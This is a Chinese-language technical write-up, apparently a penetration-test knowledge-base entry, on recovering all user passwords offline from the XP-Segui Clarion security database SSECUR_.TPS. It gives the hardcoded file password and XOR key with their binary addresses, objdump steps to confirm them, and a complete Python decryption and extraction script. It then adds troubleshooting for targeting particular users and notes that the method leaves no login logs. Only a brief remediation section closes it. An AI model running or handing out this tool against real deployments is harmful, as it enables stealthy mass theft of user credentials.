# XP-Segui / Clarion 安全库 SSECUR_.TPS —— 全量用户口令离线还原

## 结论
`SSECUR_.TPS`（XP-Segui 的 Clarion 安全库，含 `SUSER` / `SUIG_` 表）的口令保护是两层"假加密"，密钥全部硬编码在客户端 `xpse.exe` 里：

| 层 | 算法 | 密钥 | 来源 |
|---|---|---|---|
| 整文件 | Clarion 64 字节块密码（key_schedule + 两次自混 + 逐块 unmix） | 文件口令 `BOXSOFT` | `xpse.exe` 文件声明区（紧跟 `SUSER_:NOKEY` 等键声明） |
| 口令字段 | 前 8 字节逐字节 XOR | `"!@#$%^&*"` = `21 40 23 24 25 5E 26 2A` | `SecClass` 构造函数 VA `0x42d6a8`（常量 VA `0x5fcdb8`；同函数另有 `"32UTOPIA$"` @`0x5fcdac`） |
| 字段尾部 | 无 | — | 固定 2 字节明文空格 `0x20 0x20`（即 10 字节字段 = 8 密文 + 2 空格） |

结论：同时持有 `xpse.exe` 与 `SSECUR_.TPS` 即可完全离线还原全部用户口令，**不需要任何系统账号、不产生登录日志**。同一密钥 `"!@#$%^&*"` 也用于同环境遗留表（`xp-mvta.dbo.Agenpass`），说明该类应用的口令存储保护整体薄弱。

## 前置条件
1. `xpse.exe`（客户端，任意副本；版本不必与库完全一致，但密钥/文件口令要匹配）。
2. `SSECUR_.TPS`（应用共享目录，常见 `G:\Aplic\...\xp_segui\`；Clarion 数据文件通常世界可读，只读复制即可）。
3. python3，无需第三方库。
4. 全程离线：不在目标上写文件、不做在线口令尝试。

## 静态确认（先证密钥，再动数据）
```bash
# 口令字段密钥
objdump -d -M intel --start-address=0x42d6a8 --stop-address=0x42d740 xpse.exe \
  | grep -E '5fcdac|5fcdb8'
# 42d712: mov ecx,0x5fcdac   edx=9   -> "32UTOPIA$"
# 42d72a: mov ecx,0x5fcdb8   edx=8   -> "!@#$%^&*"
# 两者随后 call DWORD PTR ds:0x6e09ac（Cla$StringAssign），写入 [esi+0x1c] 的 8 字节缓冲

# 文件口令：出现在文件声明区，紧邻 SUSER 的键声明
grep -abo 'BOXSOFT\|SUSER_:NOKEY\|SUIG_:USERKEY' xpse.exe
# 形如 ... BOXSOFT\0 SUSER_:NOKEY SUSER_:NAMEKEY SUSER_:GROUPNAMEKEY ... BOXSOFT\0 SUIG_:USERKEY
```
判读：Clarion 的 `<口令>\0<表前缀>:<键名>` 形态即"该表用此口令加密"。

## 解密 + 还原（完整脚本）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SSECUR_.TPS (Clarion 安全库) 用户口令离线还原
用法:
  python3 ssecur_tps_recover.py SSECUR_.TPS                 # 解文件 + 扫口令
  python3 ssecur_tps_recover.py SSECUR_.TPS.dec --dec-only  # 只扫已解密的文件
"""
import sys

M = 0xffffffff

# ---------- Clarion 64 字节块密码（照抄自目标侧实现，勿改） ----------
def _rd(d, off): return int.from_bytes(d[off:off+4], 'little')
def _wr(d, off, v): d[off:off+4] = (v & M).to_bytes(4, 'little')

def key_schedule(pw_bytes):
    buf = bytes(pw_bytes) + b'\x00'
    T = bytearray(64)
    ptr = 0
    for i in range(64):
        if buf[ptr] == 0:
            ptr = 0
        else:
            ptr += 1
        idx = (i * 17) & 0x3f
        T[idx] = (buf[ptr] + i) & 0xff
    for _ in range(2):          # 两次自混
        mix(T, T)
    return T

def mix(a, k):
    for i in range(16):
        x = _rd(a, i * 4); j = x & 0xf
        P = _rd(k, i * 4); Q = _rd(k, j * 4)
        _wr(k, j * 4, (((Q & x) | (P & (~x & M))) + x) & M)
        _wr(k, i * 4, (((P & x) | (Q & (~x & M))) + x) & M)

def unmix(a, k):
    for i in range(15, -1, -1):
        x = _rd(a, i * 4); j = x & 0xf
        P = _rd(k, i * 4); Q = _rd(k, j * 4)
        _wr(k, i * 4, (((P - x) & x) | ((Q - x) & (~x & M))) & M)
        _wr(k, j * 4, (((Q - x) & x) | ((P - x) & (~x & M))) & M)

def crypt_block(key_table, block64, decrypt=True):
    k = bytearray(block64)
    unmix(key_table, k) if decrypt else mix(key_table, k)
    return bytes(k)

def crypt_file(key_table, data, decrypt=True):
    out = bytearray()
    for off in range(0, len(data) - len(data) % 64, 64):
        out += crypt_block(key_table, data[off:off + 64], decrypt)
    return bytes(out)

# ---------- 口令字段 ----------
FILE_PW = b'BOXSOFT'                            # 文件口令：xpse.exe 文件声明区硬编码
FIELD_KEY = bytes.fromhex('21402324255e262a')   # '!@#$%^&*'，SecClass 构造函数硬编码

def scan_passwords(d):
    """记录尾部形态: [8B 密文][0x20 0x20][0x00]；解出全可打印即候选"""
    out, i = [], 0
    while True:
        i = d.find(b'  \x00', i)
        if i < 0:
            return out
        c = d[i - 8:i]
        p = bytes(a ^ b for a, b in zip(c, FIELD_KEY))
        if len(p) == 8 and all(32 <= x < 127 for x in p):
            out.append((i - 8, p.decode('latin1')))
        i += 1

def main():
    path = sys.argv[1]
    data = open(path, 'rb').read()
    if '--dec-only' not in sys.argv and len(sys.argv) < 3:
        data = crypt_file(key_schedule(FILE_PW), data, True)
        print('[+] file decrypted, magic @0x0E =', data[14:18])
        assert data[14:18] == b'tOpS', 'tOpS 魔数不对：文件口令或块算法不符'
    hits = scan_passwords(data)
    for off, pw in hits:
        print(f'{off:#08x}  {pw}')
    print(f'[+] {len(hits)} candidate records')

if __name__ == '__main__':
    main()
```

运行：
```bash
python3 ssecur_tps_recover.py SSECUR_.TPS
# [+] file decrypted, magic @0x0E = b'tOpS'
# 0x083f45  <REDACTED>
# 0x083f7a  <REDACTED>
# ...
# [+] 110 candidate records
```

## 记录结构（自己对位时用）
```
[ login (可打印, 空格填充) ][ 1B 标志/长度 ][ 1B 姓名长度 ][ 姓名 (可打印) ]
[ 2B 其它字段 ][ 8B 口令密文 ][ 0x20 0x20 ][ 0x00 ]
```
- 10 字节口令字段 = `8B 密文 + 2 空格`；空格是明文，不参与 XOR。
- 示例（合成样本，用的是同一密钥，仅演示算法）：
  `bytes.fromhex('75057070146c151e') XOR key = "TEST1234"`。

## 判据（怎么算成功）
1. 解密后 `0x0E:0x12 == b'tOpS'`，且 `0x06`/`0x0A` 处 int32 == 文件大小（自校验；不符说明文件口令/块算法不对）。
2. 扫描结果的 8 字节字段全部可打印，形态为「常见词+1~2 位数字」「姓名缩写+编号」「纯数字 5~8 位」，且跨 4 个用户区（`0x8xxxx` / `0x9xxxx` / `0xAxxxx` / `0xBxxxx`）表现一致、无乱码 —— 固定密钥、无 salt。
3. 反向自证：把明文 XOR 回去 == 原 8 字节密文。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| `tOpS` 魔数不对 / 整体乱码 | 文件口令不是 `BOXSOFT`；换版本 `xpse.exe` 重新 grep 文件声明区，或该库不属于 XP-Segui |
| 扫出的记录很少 / 多为不可打印 | 尾部锚点不是 `"  \x00"`（版本差异）：hexdump 一条已知记录手工对齐 `姓名 → 1~2B → 8B 密文 → 20 20` |
| 记录数正常但明文乱码 | 密钥不对（例如用了 `"32UTOPIA$"`）；两个常量都在同一构造函数，别选错 |
| 只想要指定用户 | 先按姓名可打印串定位，从姓名结束处向后 1~3 字节取 8 字节做 XOR |
| 文件长度不是 64 的整数倍 | 正常：末尾不足 64 字节的残块保持原样，别丢 |

## 与关联知识的关系
同一环境中 `xp-mvta.dbo.Agenpass`（SQL Server `nchar(10)` 列）用的是完全相同的 8 字节 XOR 密钥，但载体与取数路径不同（表数据 vs Clarion 文件 + 块密码）。见 KB `agenpass-nchar10-static-xor8-key-reversible-credential-recov`。

## 修复建议
- 口令改为单向加盐哈希（Clarion 侧不再可逆存储），全面轮换；
- `SE` 数据目录收紧到应用服务账号，移除普通用户/共享读权；
- 客户端二进制不应再承载任何可解密数据的密钥。